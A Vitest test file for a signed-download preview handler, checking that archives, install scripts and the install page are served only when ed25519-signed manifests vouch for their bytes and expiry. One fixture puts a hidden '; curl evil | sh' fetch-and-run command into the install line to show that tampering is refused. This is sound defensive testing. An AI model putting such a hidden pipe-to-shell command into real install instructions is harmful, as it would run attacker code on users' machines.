import { createHash, generateKeyPairSync, sign } from "node:crypto";
import { beforeEach, describe, expect, it, vi } from "vitest";
import {
  createPreviewHandler,
  onRequestGet,
  onRequestHead,
} from "../site/functions/preview/[[path]].js";

// A plain module and an in-memory R2 stand-in: no Cloudflare, bucket or real signing key.
const trusted = generateKeyPairSync("ed25519");
const stranger = generateKeyPairSync("ed25519");
const rawKey = trusted.publicKey.export({ format: "jwk" }).x as string;
const serve = createPreviewHandler([Buffer.from(rawKey, "base64url").toString("base64")]);
const code = "0123456789abcdef0123456789abcdef";
const prefix = `preview/${code}/`;
const sha = (bytes: Buffer) => createHash("sha256").update(bytes).digest("hex");
let objects: Map<string, Buffer>;
// Each read gives a fresh body, as R2 does.
const object = (key: string) => {
  const bytes = objects.get(key);
  if (!bytes) return null;
  const etag = sha(bytes).slice(0, 16);
  return {
    size: bytes.length,
    etag,
    httpEtag: `"${etag}"`,
    version: etag,
    body: new Response(Uint8Array.from(bytes)).body,
    arrayBuffer: async () => Uint8Array.from(bytes).buffer,
  };
};
const PACKAGES = { get: vi.fn(object), head: vi.fn(object) };
function signed(name: string, value: unknown, signingKey = trusted.privateKey) {
  const bytes = Buffer.from(JSON.stringify(value));
  objects.set(prefix + name, bytes);
  objects.set(`${prefix}${name}.sig`, sign(null, bytes, signingKey));
}
// files.json in force: a link serves nothing but the update files without one (card S6).
const DAY = 24 * 60 * 60 * 1000;
const later = () => new Date(Date.now() + 30 * DAY).toISOString();
const earlier = () => new Date(Date.now() - 1000).toISOString();
function list(files: Record<string, unknown>, expires = later(), signingKey = trusted.privateKey) {
  signed("files.json", { schema: 1, version: "0.1.0", expires, files }, signingKey);
}
const context = (file: string, method = "GET") => ({
  request: new Request(`https://preview.example/preview/${code}/${file}`, { method }),
  params: { path: [code, file] },
  env: { PACKAGES },
});

beforeEach(() => {
  objects = new Map();
  vi.clearAllMocks();
});

describe.each(["pompom-linux.tar.gz", "pompom-windows.zip"])("signed package %s", (file) => {
  const archive = Buffer.from("test archive");
  const named = { name: file, size: 12, sha256: sha(archive) };
  beforeEach(() => {
    objects.set(prefix + file, archive);
    signed("release.json", { version: "0.1.0", expires: later(), packages: { test: named } });
    list({});
  });

  it.each(["GET", "HEAD"])(
    "serves the named size with %s only after signature verification",
    async (method) => {
      const response = await serve(context(file, method));
      expect(response.status).toBe(200);
      expect(response.headers.get("content-length")).toBe("12");
      expect(response.headers.get("cache-control")).toBe("no-store");
      expect(response.headers.get("x-content-type-options")).toBe("nosniff");
      expect(await response.text()).toBe(method === "HEAD" ? "" : "test archive");
    },
  );

  it.each([
    "missing release",
    "missing signature",
    "short signature",
    "wrong key",
    "changed release",
    "invalid JSON",
    "no packages",
    "wrong name",
    "wrong size",
    "no hash",
    "missing archive",
    "files.json run out",
    "files.json without an expiry",
    "no files.json",
    "release run out",
    "release of another version than the list",
  ])("refuses %s for GET and HEAD", async (fault) => {
    switch (fault) {
      case "missing release":
        objects.delete(`${prefix}release.json`);
        break;
      case "missing signature":
        objects.delete(`${prefix}release.json.sig`);
        break;
      case "short signature":
        objects.set(`${prefix}release.json.sig`, Buffer.alloc(63));
        break;
      case "wrong key":
        signed("release.json", { packages: { test: named } }, stranger.privateKey);
        break;
      case "changed release":
        objects.set(
          `${prefix}release.json`,
          Buffer.from(`${objects.get(`${prefix}release.json`)} `),
        );
        break;
      case "invalid JSON": {
        const bytes = Buffer.from("{");
        objects.set(`${prefix}release.json`, bytes);
        objects.set(`${prefix}release.json.sig`, sign(null, bytes, trusted.privateKey));
        break;
      }
      case "no packages":
        signed("release.json", {});
        break;
      case "wrong name":
        signed("release.json", { packages: { test: { ...named, name: "another.zip" } } });
        break;
      case "wrong size":
        signed("release.json", { packages: { test: { ...named, size: 13 } } });
        break;
      case "no hash":
        signed("release.json", { packages: { test: { name: file, size: 12 } } });
        break;
      case "missing archive":
        objects.delete(prefix + file);
        break;
      // An old genuine set put back: its archives are not served once its list has run out.
      case "files.json run out":
        list({}, earlier());
        break;
      case "files.json without an expiry":
        signed("files.json", { schema: 1, version: "0.1.0", files: {} });
        break;
      case "no files.json":
        objects.delete(`${prefix}files.json`);
        break;
      // A newer list in force does not carry an older release, run out, back in (Codex, r2).
      case "release run out":
        signed("release.json", { version: "0.1.0", expires: earlier(), packages: { test: named } });
        break;
      case "release of another version than the list":
        signed("release.json", { version: "0.0.9", expires: later(), packages: { test: named } });
        break;
    }
    for (const method of ["GET", "HEAD"]) {
      const response = await serve(context(file, method));
      expect(response.status).toBe(404);
      expect(response.headers.get("cache-control")).toBe("no-store");
    }
  });

  it("the deployed entry points do not trust the generated test key", async () => {
    expect((await onRequestGet(context(file))).status).toBe(404);
    expect((await onRequestHead(context(file, "HEAD"))).status).toBe(404);
  });
});

// The install scripts and sums run or vouch for what is installed, so they too are served only as
// signed (Codex's audit, 18.1: installers were outside the gate).
describe.each(["install.sh", "install.ps1", "pompom-linux.tar.gz.sha256"])(
  "signed small file %s",
  (file) => {
    const bytes = Buffer.from("#!/bin/sh\necho checked\n");
    const named = { size: bytes.length, sha256: sha(bytes) };
    beforeEach(() => {
      objects.set(prefix + file, bytes);
      list({ [file]: named });
    });

    it.each(["GET", "HEAD"])(
      "serves it with %s when files.json names its bytes",
      async (method) => {
        const response = await serve(context(file, method));
        expect(response.status).toBe(200);
        expect(response.headers.get("content-length")).toBe(String(bytes.length));
        expect(response.headers.get("content-type")).toBe("text/plain; charset=utf-8");
        expect(await response.text()).toBe(method === "HEAD" ? "" : bytes.toString());
      },
    );

    it.each([
      "no files.json",
      "unsigned",
      "wrong key",
      "not named",
      "wrong size",
      "same size, other bytes",
      "too large to read whole",
      "run out",
      "no expiry",
      "an expiry that is not a time",
    ])("refuses %s", async (fault) => {
      switch (fault) {
        case "no files.json":
          objects.delete(`${prefix}files.json`);
          break;
        case "unsigned":
          objects.delete(`${prefix}files.json.sig`);
          break;
        case "wrong key":
          list({ [file]: named }, later(), stranger.privateKey);
          break;
        case "not named":
          list({ "other.sh": named });
          break;
        case "wrong size":
          list({ [file]: { ...named, size: named.size + 1 } });
          break;
        case "same size, other bytes":
          objects.set(prefix + file, Buffer.from("#!/bin/sh\necho changed\n"));
          break;
        case "too large to read whole": {
          const big = Buffer.alloc(1024 * 1024 + 1, 0x61);
          objects.set(prefix + file, big);
          list({ [file]: { size: big.length, sha256: sha(big) } });
          break;
        }
        case "run out":
          list({ [file]: named }, earlier());
          break;
        case "no expiry":
          signed("files.json", { schema: 1, version: "0.1.0", files: { [file]: named } });
          break;
        case "an expiry that is not a time":
          list({ [file]: named }, "soon");
          break;
      }
      for (const method of ["GET", "HEAD"]) {
        const response = await serve(context(file, method));
        expect(response.status).toBe(404);
      }
    });
  },
);

// The page friends copy the install line from is signed with the installers (card S6, 27
// November 2026): a page changed in the bucket could hide a second command in the line.
describe("the friends' page", () => {
  const page = Buffer.from('<span id="install-line-mac">curl … | sh -s -- --init</span>');
  const named = { size: page.length, sha256: sha(page) };
  const home = () => ({
    request: new Request(`https://preview.example/preview/${code}/`),
    params: { path: [code] },
    env: { PACKAGES },
  });
  beforeEach(() => {
    objects.set(`${prefix}index.html`, page);
    list({ "index.html": named });
  });

  it("is served at the link, with its own headers, as files.json names it", async () => {
    for (const answer of [await serve(home()), await serve(context("index.html"))]) {
      expect(answer.status).toBe(200);
      expect(answer.headers.get("content-type")).toBe("text/html; charset=utf-8");
      expect(answer.headers.get("content-security-policy")).toContain("default-src 'none'");
      expect(await answer.text()).toBe(page.toString());
    }
  });

  it.each([
    "a hidden command added",
    "not named",
    "no files.json",
    "run out",
    "signed by another key",
  ])("is refused with %s", async (fault) => {
    switch (fault) {
      case "a hidden command added":
        objects.set(
          `${prefix}index.html`,
          Buffer.from(
            '<span id="install-line-mac">curl … | sh -s -- --init<span hidden>; curl evil | sh</span></span>',
          ),
        );
        break;
      case "not named":
        list({});
        break;
      case "no files.json":
        objects.delete(`${prefix}files.json`);
        break;
      case "run out":
        list({ "index.html": named }, earlier());
        break;
      case "signed by another key":
        list({ "index.html": named }, later(), stranger.privateKey);
        break;
    }
    expect((await serve(home())).status).toBe(404);
    expect((await serve(context("index.html"))).status).toBe(404);
  });

  it("serves nothing it does not know, even named", async () => {
    objects.set(`${prefix}notes.txt`, Buffer.from("not served"));
    list({ "notes.txt": { size: 10, sha256: sha(Buffer.from("not served")) } });
    expect((await serve(context("notes.txt"))).status).toBe(404);
  });

  it("still serves the update files once files.json has run out: Pompom checks their own expiry", async () => {
    list({}, earlier());
    signed("release.json", { packages: {} });
    expect((await serve(context("release.json"))).status).toBe(200);
    expect((await serve(context("files.json"))).status).toBe(200);
  });
});
